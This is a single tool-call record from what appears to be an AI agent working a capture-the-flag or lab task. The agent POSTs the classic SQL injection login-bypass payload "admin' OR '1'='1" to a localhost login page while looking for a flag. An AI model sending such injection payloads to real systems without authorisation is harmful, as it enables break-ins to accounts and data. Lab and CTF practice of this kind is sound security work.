# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用 POST 发送第一个 SQL 注入认证绕过 payload

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察是否跳转/出现 flag 或与基线差异","directly_call_identifier":"login_sqli_payload_post","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' OR '1'='1\u0026password=x","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32883/login.php"},"human_readable_thought":"用 POST 发送第一个 SQL 注入认证绕过 payload","identifier":"login_sqli_payload_post"}
```

